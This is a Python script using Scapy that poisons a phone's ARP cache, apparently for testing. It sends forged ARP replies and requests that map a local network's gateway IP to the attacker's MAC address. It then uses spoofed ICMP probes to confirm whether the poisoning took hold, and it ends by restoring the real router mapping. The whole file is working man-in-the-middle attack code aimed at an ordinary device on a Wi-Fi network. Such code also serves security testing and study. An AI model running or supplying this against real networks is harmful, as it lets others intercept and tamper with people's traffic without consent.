"""Does the phone actually install our poisoned gateway mapping?

Oracle: send an ICMP echo request to the phone with IP src = gateway and
Ether src = our MAC. The phone's reply is routed by its ARP cache:
  * reply arrives at our MAC  -> cache says gateway is us (poison accepted)
  * no reply at our MAC       -> cache still says gateway is the router

Runs baseline, then after an unsolicited ARP reply, then after an ARP request
whose sender mapping is the gateway. Restores with the real router MAC.

Usage: python arp_cache_oracle.py
"""
from __future__ import annotations

import time

from scapy.all import (ARP, ICMP, IP, Ether, get_if_hwaddr, sendp, sniff)

PHONE_IP = "192.168.8.102"
PHONE_MAC = "<WIFI_ADDRESS>"
GW_IP = "192.168.8.1"
GW_MAC = "d8:d8:66:4f:55:00"
OUR_MAC = get_if_hwaddr("Ethernet")


def probe(label: str) -> bool:
    seen = {"reply": False}

    def cb(pkt):
        if (pkt.haslayer(ICMP) and pkt[ICMP].type == 0
                and pkt[IP].src == PHONE_IP and pkt[IP].dst == GW_IP):
            seen["reply"] = True

    import threading
    t = threading.Thread(target=lambda: sniff(
        filter=f"icmp and host {PHONE_IP}", timeout=3, prn=cb, store=False))
    t.start()
    time.sleep(0.3)
    pkt = (Ether(dst=PHONE_MAC, src=OUR_MAC) /
           IP(src=GW_IP, dst=PHONE_IP) /
           ICMP(type=8, id=0x1234, seq=1) / b"probe")
    sendp(pkt, verbose=False)
    t.join()
    print(f"  {label:<32} reply_to_us={seen['reply']}", flush=True)
    return seen["reply"]


def poison_reply():
    sendp(Ether(dst=PHONE_MAC, src=OUR_MAC) /
          ARP(op=2, psrc=GW_IP, pdst=PHONE_IP, hwsrc=OUR_MAC, hwdst=PHONE_MAC),
          verbose=False)


def poison_request():
    sendp(Ether(dst=PHONE_MAC, src=OUR_MAC) /
          ARP(op=1, psrc=GW_IP, pdst=PHONE_IP, hwsrc=OUR_MAC,
              hwdst="00:00:00:00:00:00"), verbose=False)


def restore():
    for _ in range(5):
        sendp(Ether(dst=PHONE_MAC, src=GW_MAC) /
              ARP(op=2, psrc=GW_IP, pdst=PHONE_IP, hwsrc=GW_MAC,
                  hwdst=PHONE_MAC), verbose=False)
        time.sleep(0.1)


print("[*] baseline")
probe("baseline")
print("[*] after unsolicited ARP reply")
for _ in range(4):
    poison_reply()
    time.sleep(0.1)
time.sleep(0.4)
probe("after reply")
print("[*] after ARP request (sender mapping)")
for _ in range(4):
    poison_request()
    time.sleep(0.1)
time.sleep(0.4)
probe("after request")
restore()
print("[*] restored")
